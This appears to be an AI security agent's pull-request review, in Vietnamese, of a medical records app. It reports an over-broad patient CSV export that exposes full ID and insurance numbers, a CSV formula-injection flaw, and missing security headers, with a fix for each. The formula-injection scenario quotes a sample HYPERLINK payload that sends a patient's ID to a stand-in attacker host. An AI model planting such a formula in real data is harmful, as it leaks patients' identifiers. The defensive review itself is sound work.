<!-- secagent-report -->
## 🛡️ AI Security Agent

**Code của PR này:** 🔴 2 lỗi cần sửa (2 do Agent tự tìm, công cụ quét không báo)

📋 10 cảnh báo khi quét ứng dụng đang chạy, xem cuối báo cáo · commit `7a00a81`

### 🔴 Lỗi cần sửa

| | Mức | Lỗ hổng | Vị trí | Nguồn | Độ tin cậy |
|---|---|---|---|---|---|
| 🔴 TP | HIGH | Xuất CSV bệnh nhân mở cho DOCTOR/NURSE và xuất CCCD, BHYT đầy đủ (không che) | `app/medicare/patient/router.py:98` | agent | 0.95 |
| 🔴 TP | MEDIUM | CSV export không trung hòa ô bắt đầu bằng =,+,-,@ (CSV/formula injection) | `app/medicare/common/csv_export.py:14` | agent | 0.90 |

### Chi tiết

#### 🔴 TP · HIGH · Xuất CSV bệnh nhân mở cho DOCTOR/NURSE và xuất CCCD, BHYT đầy đủ (không che) — `app/medicare/patient/router.py:98`

CWE-285 · OWASP A01 · vi phạm R-19 · độ tin cậy 0.95 · nguồn: agent

**Phân tích:** Route /patients/export dùng `staff_user` = require_roles(RECEPTIONIST, ADMIN, DOCTOR, NURSE). Theo ma trận phân quyền, chỉ ADMIN và RECEPTIONIST được xuất danh sách bệnh nhân. Ngoài ra handler ghi thẳng `p.national_id` và `p.insurance_number` vào CSV mà không qua `policy.can_view_identifiers` hay `mask` (R-11, R-19). Bác sĩ và y tá do đó tải được CCCD và mã BHYT đầy đủ của mọi bệnh nhân cùng khoa hoặc do mình phụ trách, trong khi trên trang danh sách các trường này bị che. Test chỉ kiểm tra vai trò PATIENT bị 403 nên không phát hiện lỗi này.

**Kịch bản khai thác:** Một y tá đăng nhập và mở /patients/export. Cô ta nhận file CSV chứa CCCD và mã BHYT đầy đủ của tới 5000 bệnh nhân thuộc khoa mình, dù giao diện chỉ hiển thị 4 ký tự cuối. Dữ liệu này có thể bị mang ra ngoài hoặc lạm dụng.

**Đề xuất sửa:** Trong app/medicare/patient/router.py, đổi dependency của export_patients từ `staff_user` sang `editor_user` (EDITORS = RECEPTIONIST, ADMIN). Nên thêm một hàm `can_export_patients(user)` vào app/medicare/policy.py (ghi R-19 trong docstring) và gọi nó. Khi dựng từng dòng CSV, lấy CCCD và BHYT qua `_identifiers(user, p)` (dùng `policy.can_view_identifiers` và `mask`) thay vì đọc trực tiếp `p.national_id`, `p.insurance_number`. Thêm test: DOCTOR và NURSE nhận 403 khi gọi /patients/export.

#### 🔴 TP · MEDIUM · CSV export không trung hòa ô bắt đầu bằng =,+,-,@ (CSV/formula injection) — `app/medicare/common/csv_export.py:14`

CWE-1236 · OWASP A05 · vi phạm R-19 · độ tin cậy 0.90 · nguồn: agent

**Phân tích:** `csv_response` chỉ chuyển giá trị sang `str` rồi ghi bằng csv.writer. Hàm không xử lý ô bắt đầu bằng `=`, `+`, `-`, `@`, tab hay xuống dòng, như R-19 yêu cầu. Các trường như họ tên, địa chỉ, số điện thoại do lễ tân hoặc admin nhập (hoặc do bệnh nhân qua luồng khác). Khi người khác mở file bằng Excel, công thức trong ô sẽ được thực thi.

**Kịch bản khai thác:** Một người dùng lưu địa chỉ bệnh nhân là `=HYPERLINK("http://evil/?d="&E2,"click")`. Admin xuất CSV và mở bằng Excel. Công thức chạy và rò rỉ CCCD ở cột bên cạnh ra máy chủ của kẻ tấn công, hoặc kích hoạt DDE.

**Đề xuất sửa:** Trong app/medicare/common/csv_export.py, hàm csv_response: với mỗi ô sau khi chuyển sang chuỗi, nếu bắt đầu bằng một trong `=`, `+`, `-`, `@`, tab (`\t`) hoặc `\r`/`\n` thì thêm tiền tố dấu nháy đơn `'` (hoặc ký tự vô hại khác) trước khi ghi. Đặt logic này trong một hàm riêng để mọi lần xuất sau này dùng chung. Thêm test với họ tên và địa chỉ bắt đầu bằng `=`, `+`, `-`, `@`.

<details><summary>📋 Cảnh báo khi quét ứng dụng đang chạy (ZAP): 10</summary>

Các cảnh báo này đến từ việc quét ứng dụng đang chạy. Chúng thường là cấu hình chung của ứng dụng (ví dụ header bảo mật), có thể đã có từ trước PR này, và không làm PR bị chặn ở mức MEDIUM/LOW.

| Kết luận | Mức | Cảnh báo | Route | Phân tích | Đề xuất sửa |
|---|---|---|---|---|---|
| xác nhận | MEDIUM | 10020 (zap) | `GET /`, `GET /login` | Ứng dụng không đặt X-Frame-Options hay CSP frame-ancestors ở đâu cả. create_app chỉ có middleware cho lỗi, session và metrics, và tìm trong repo không thấy header nào. Trang HTML có thể bị nhúng vào iframe (clickjacking). | Thêm một middleware security headers trong app/medicare/main.py (create_app) hoặc app/medicare/common. Middleware đặt `X-Frame-Options: DENY`, `X-Content-Type-Options: nosniff` và `Content-Security-Policy` (có `frame-ancestors 'none'`, `default-src 'self'`) cho mọi response, kể cả redirect, lỗi và /health. |
| xác nhận | MEDIUM | 10038 (zap) | `GET /login`, `POST /appointments`, `POST /appointments/{appointment_id}/cancel`, `POST /appointments/{appointment_id}/confirm`, `POST /patients`, `POST /patients/{patient_id}/edit` | Response của /login thiếu `X-Content-Type-Options: nosniff` và CSP (rule 10021 và 10038). App không đặt header nào. Mức thực tế là thấp đến trung bình, nhưng sửa rất rẻ. | Thêm middleware security headers trong create_app (app/medicare/main.py) đặt `X-Content-Type-Options: nosniff` và một CSP chặt cho mọi response. |
| xác nhận | LOW | 10021 (zap) | `GET /`, `GET /health` | Trang / thiếu `X-Content-Type-Options: nosniff`, vì app không đặt header này ở đâu. | Thêm `X-Content-Type-Options: nosniff` trong middleware security headers ở app/medicare/main.py. |

</details>

---
<sub>model `claude-sonnet-5-5` · chiến lược `agent` · 50.0 s · 7 lần gọi LLM · 23 lần gọi công cụ · 138346 token vào / 8114 token ra · ≈ $0.3578 · chạm giới hạn: không</sub>
